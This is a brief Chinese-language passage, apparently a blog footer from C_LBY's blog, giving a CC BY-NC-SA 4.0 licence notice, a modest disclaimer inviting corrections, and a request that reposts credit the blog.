国际许可协议(CC BY-NC-SA 4.0) 发布.](https://creativecommons.org/licenses/by-nc-sa/4.0/deed.zh)
因本人技术水平和知识面有限, 内容如有纰漏或者需要修正的地方, 欢迎大家指正。转载请注明来自[C_LBY's blog](https://c-lby.github.io)！
